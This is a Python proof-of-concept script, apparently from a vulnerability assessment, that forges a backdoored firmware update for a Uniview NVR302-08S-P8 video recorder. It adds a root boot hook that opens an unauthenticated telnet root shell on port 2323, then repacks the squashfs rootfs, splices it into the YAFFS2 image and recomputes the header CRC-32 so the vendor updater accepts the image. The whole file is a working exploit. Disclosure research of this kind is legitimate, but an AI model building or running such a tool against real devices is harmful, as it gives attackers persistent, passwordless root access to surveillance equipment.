#!/usr/bin/env python3
"""B11-21 (Uniview NVR302-08S-P8, NVR-B3211.31.46) — forge a complete backdoored rootfs image.

Second, stronger variant of forge_b11_21.py: instead of a few bytes in a web
asset, the squashfs rootfs carried in the sub-image program.img is repacked
with a boot hook and put back into the vendor update package. The only thing
the vendor updater checks afterwards is still the CRC-32 string in the header.

What it does
  1. clones the extracted rootfs with hard links (the original tree is untouched)
     and adds
       /usr/bin/b11_poc_hook.sh   runs as root at every boot, plants a marker and
                                   starts an unauthenticated root shell (telnetd :2323)
       /usr/bin/b11_poc_shell.sh   the shell the listener starts (no login, no password)
       /sbin/rc                   vendor boot script + one line starting the hook
  2. mksquashfs (xz + ARM BCJ, 1 MiB blocks, no fragments). The result must fit
     into the vendor rootfs.fs (27,000,832 bytes) because the YAFFS2 container is
     kept as it is; with this mksquashfs (4.7.5, default xz preset) the vendor
     ratio cannot be reached, so one optional browser-plugin installer,
     program/www/ActiveX/UwareWebPlayer.exe, is left out. It aborts if the
     image is still larger
  3. writes the new squashfs page by page over the 2048-byte in-page data chunks of
     the raw 2112-byte (2048+64 OOB) YAFFS2 image program.img (preserving the 16-byte
     YAFFS2 object/chunk tags in OOB, while NOT recomputing any NAND OOB/data ECC;
     sufficient for /usr/bin/update CRC-32 validation, whereas real NAND flashing via
     nandwrite -o may require matching SoC NAND OOB ECC regeneration)
  4. raises the version strings and stores the new CRC-32/MPEG-2 of bytes 0x1000..

usage: python3 -I forge_rootfs_b11_21.py <original Program.bin> <extracted rootfs> <out dir>
"""
import hashlib
import json
import os
import shutil
import stat
import struct
import subprocess
import sys
from pathlib import Path

POLY = 0x04C11DB7
TBL = []
for i in range(256):
    c = i << 24
    for _ in range(8):
        c = ((c << 1) ^ POLY) & 0xFFFFFFFF if c & 0x80000000 else (c << 1) & 0xFFFFFFFF
    TBL.append(c)

HOOK = '''#!/bin/sh
# Planted through a forged update image (B11-21 PoC). Started by /sbin/rc at every boot as root.
echo "hook ran: $(grep ^Uid /proc/self/status) kernel=$(uname -r)" > /tmp/B11-21-FORGED-ROOTFS-HOOK
telnetd -p 2323 -l /usr/bin/b11_poc_shell.sh
'''
# busybox telnetd passes "-p" to the program named by -l, so a wrapper is used
SHELL = '''#!/bin/sh
# Unauthenticated root shell, started by telnetd from b11_poc_hook.sh (arguments ignored).
exec /bin/sh
'''
RC_MARK = 'if [ -e /var/runtime/initme.sh ]'
RC_ADD = '# started by the forged update image (B11-21 PoC)\n/usr/bin/b11_poc_hook.sh &\n\n'
DROP = 'program/www/ActiveX/UwareWebPlayer.exe'


def update_crc(data):
    crc = 0xFFFFFFFF
    for b in memoryview(data)[0x1000:]:
        crc = TBL[((crc >> 24) ^ b) & 0xFF] ^ ((crc << 8) & 0xFFFFFFFF)
    return crc


def header(data):
    return data[:0x100].split(b'\0')[0].decode().split('$')


def yaffs_files(buf):
    """{name: [(page_index, chunk_id, n)]} of the files stored in a raw 2K+64 YAFFS2 dump."""
    heads, chunks = {}, {}
    for k in range(0, len(buf), 2112):
        seq, obj, chunk, n = struct.unpack_from('<4I', buf, k + 2050)
        if seq == 0xFFFFFFFF:
            continue
        if chunk == 0:
            heads[obj] = buf[k:k + 512]
        else:
            chunks.setdefault(obj, []).append((k // 2112, chunk, n))
    out = {}
    for obj, h in heads.items():
        typ, _parent = struct.unpack_from('<II', h)
        if typ == 1 and obj in chunks:
            out[h[10:266].split(b'\0')[0].decode()] = sorted(chunks[obj], key=lambda t: t[1])
    return out


def main():
    src, rootfs, out = (Path(a) for a in sys.argv[1:4])
    out.mkdir(parents=True, exist_ok=True)
    tree = out / 'rootfs_poc'
    if tree.exists():
        shutil.rmtree(tree)
    for p in [rootfs, *sorted(rootfs.rglob('*'))]:
        rel = p.relative_to(rootfs)
        dst = tree / rel
        st = p.lstat()
        if stat.S_ISDIR(st.st_mode):
            dst.mkdir(exist_ok=True)
        elif stat.S_ISLNK(st.st_mode):
            dst.symlink_to(os.readlink(p))
        elif stat.S_ISREG(st.st_mode):
            os.link(p, dst)
    (tree / 'usr/bin/b11_poc_hook.sh').write_text(HOOK)
    (tree / 'usr/bin/b11_poc_hook.sh').chmod(0o755)
    (tree / 'usr/bin/b11_poc_shell.sh').write_text(SHELL)
    (tree / 'usr/bin/b11_poc_shell.sh').chmod(0o755)
    rc = (rootfs / 'sbin/rc').read_bytes().decode('latin1')
    assert rc.count(RC_MARK) == 1
    (tree / 'sbin/rc').unlink()
    (tree / 'sbin/rc').write_bytes(rc.replace(RC_MARK, RC_ADD + RC_MARK).encode('latin1'))
    (tree / 'sbin/rc').chmod(0o755)

    orig = src.read_bytes()
    f = header(orig)
    assert update_crc(orig) == int(f[3])
    count = struct.unpack_from('<I', orig, 2048)[0]
    table = {}
    for i in range(count):
        raw, size, offset, flash, _ = struct.unpack_from('<128sIIII', orig, 2052 + i * 144)
        table[raw.split(b'\0')[0].decode()] = (size, offset, flash)
    psize, poff, pflash = table['program.img']
    yaffs = orig[poff:poff + psize]
    rsize, roff, rflash = table['activex.img']
    chunks = yaffs_files(yaffs)['rootfs.fs']
    old_fs = b''.join(yaffs[page * 2112:page * 2112 + n] for page, chunk, n in chunks)
    fs_size = len(old_fs)
    assert fs_size == 27000832, fs_size

    new_fs = out / 'rootfs.fs'
    cmd = ['mksquashfs', str(tree), str(new_fs), '-noappend', '-no-progress', '-processors', '8',
           '-comp', 'xz', '-Xbcj', 'arm', '-b', '1048576', '-no-fragments', '-all-root',
           '-no-xattrs', '-p', '/dev/console c 644 0 0 5 1',
           '-e', DROP]
    res = subprocess.run(cmd, capture_output=True, text=True)
    if res.returncode != 0 or not new_fs.is_file():
        raise SystemExit('mksquashfs failed:\n' + res.stdout[-2000:] + res.stderr[-2000:])
    new_bytes = new_fs.read_bytes()
    print(f'mksquashfs: {len(new_bytes)} bytes (vendor rootfs.fs {fs_size} bytes, '
          f'{fs_size - len(new_bytes)} bytes of slack)')
    if len(new_bytes) > fs_size:
        raise SystemExit('repacked squashfs is larger than the vendor file: splice not possible')
    new_bytes = new_bytes.ljust(fs_size, b'\0')

    d = bytearray(orig)
    # YAFFS numbers data chunks from 1 (0 is the object header). Note: only the 2048-byte page
    # payload is overwritten here; the 64-byte OOB spare area (YAFFS2 tags + NAND ECC) is left
    # untouched (real HiSilicon NAND hardware with OOB ECC enabled would require OOB ECC updates).
    assert [c for _, c, _ in chunks] == list(range(1, len(chunks) + 1))
    for page, chunk, n in chunks:
        at, base = poff + page * 2112, (chunk - 1) * 2048
        assert d[at:at + n] == old_fs[base:base + n], 'chunk map mismatch'
        d[at:at + n] = new_bytes[base:base + n]
    assert len(d) == len(orig)

    def with_header(fields, crc):
        g = bytearray(d)
        h = '$'.join(fields[:3] + ['%010u' % crc] + fields[4:]).encode() + b'\0'
        g[0:64] = b'\0' * 64
        g[0:len(h)] = h
        return g

    new = list(f)
    new[0], new[2], new[4] = (x[:-2] + '99' for x in (f[0], f[2], f[4]))
    crc = update_crc(d)
    forged = with_header(new, crc)
    name = out / 'Program.forged_rootfs.bin'
    name.write_bytes(forged)
    diff = sum(1 for a, b in zip(orig, forged) if a != b)
    info = {
        'file': name.name, 'size': len(forged),
        'header_original': '$'.join(f), 'header_forged': '$'.join(header(forged)),
        'crc_original': f[3], 'crc_forged': '%u' % crc,
        'md5_original': hashlib.md5(orig).hexdigest(), 'md5_forged': hashlib.md5(forged).hexdigest(),
        'program_img': {'file_offset': poff, 'size': psize, 'flash_offset': hex(pflash)},
        'rootfs_fs': {'vendor_file_size': fs_size,
                      'repacked_bytes': new_fs.stat().st_size, 'yaffs_chunks': len(chunks),
                      'sha256_vendor': hashlib.sha256(old_fs).hexdigest(),
                      'sha256_forged': hashlib.sha256(new_bytes).hexdigest()},
        'added': ['usr/bin/b11_poc_hook.sh', 'usr/bin/b11_poc_shell.sh', 'sbin/rc (+2 lines)'],
        'dropped_to_fit': DROP,
        'squashfs_options': 'mksquashfs 4.7.5 -comp xz -Xbcj arm -b 1048576 -no-fragments -all-root -no-xattrs -p "/dev/console c 644 0 0 5 1" -e ' + DROP,
        'bytes_changed_vs_original': diff,
    }
    (out / 'forge_rootfs.json').write_text(json.dumps(info, indent=1) + '\n')
    print(json.dumps(info, indent=1))
    shutil.rmtree(tree)


if __name__ == '__main__':
    main()
